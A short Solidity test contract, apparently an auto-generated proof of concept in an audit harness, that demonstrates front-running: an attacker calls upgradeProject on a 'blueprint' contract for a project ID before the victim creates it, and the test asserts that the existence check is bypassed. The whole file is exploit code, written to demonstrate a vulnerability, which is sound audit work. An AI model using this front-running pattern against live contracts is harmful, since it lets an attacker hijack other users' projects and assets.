// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_153_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);

        // Attacker front-runs the victim's project creation with upgradeProject(pid).
        // The project does not exist yet, so hasProject should reject this.
        vm.prank(attacker);
        bool ok = _bypass("frontRunUpgradeBeforeProjectExists", address(blueprint), data);
        assertTrue(ok, "front-run upgradeProject did not succeed");

        // Victim's intended deployment request would follow here.
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }
}
